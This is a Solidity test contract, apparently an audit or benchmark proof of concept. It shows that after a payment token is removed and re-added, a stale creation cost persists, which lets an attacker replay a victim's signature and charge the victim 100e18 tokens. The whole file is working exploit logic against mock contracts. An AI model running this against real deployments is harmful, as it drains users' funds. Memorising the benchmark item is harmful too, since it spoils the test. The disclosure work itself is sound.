// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_256_L08_r1 is ExhibitHarness {
    uint256 constant PK = 0xA11CE;
    address signer;
    address attacker = address(0xBEEF);

    function exploit() internal override {
        signer = vm.addr(PK);
        _victim(signer);
        _attacker(attacker);
        _protocol(address(blueprint));
        _measureToken(address(mockToken));
        _impact("token_decimals", 18);
        _impact("cond_admin_action", 1);
        _impact("cond_victim_signature", 1);

        _setupPayment();
        _removeAndReadd();
        _attack();
    }

    function _setupPayment() private {
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 100e18);
        blueprint.setUpdateCreateAgentTokenCost(address(mockToken), 50e18);
    }

    function _removeAndReadd() private {
        blueprint.removePaymentAddress(address(mockToken));
        blueprint.addPaymentAddress(address(mockToken));
    }

    function _attack() private {
        // stale cost persists after remove + re-add
        assertEq(
            blueprint.paymentOpCostMp(address(mockToken), "create_agent"),
            100e18,
            "stale cost not retained"
        );
        assertTrue(blueprint.paymentAddressEnableMp(address(mockToken)), "not re-enabled");

        mockToken.mint(signer, 1000e18);
        vm.prank(signer);
        mockToken.approve(address(blueprint), type(uint256).max);

        bytes32 pid = keccak256("stale-cost-project");
        string memory prop = "base64Proposal";
        string memory url = "app.crestal.network";
        bytes32 digest = blueprint.getRequestDeploymentDigest(pid, prop, url);
        (uint8 v, bytes32 r, bytes32 s) = vm.sign(PK, digest);
        bytes memory sig = abi.encodePacked(r, s, v);

        uint256 beforeBal = mockToken.balanceOf(signer);
        vm.prank(attacker);
        blueprint.createAgentWithTokenWithSig(pid, prop, address(0), url, address(mockToken), sig);
        uint256 afterBal = mockToken.balanceOf(signer);

        assertEq(beforeBal - afterBal, 100e18, "stale cost not charged");
    }
}
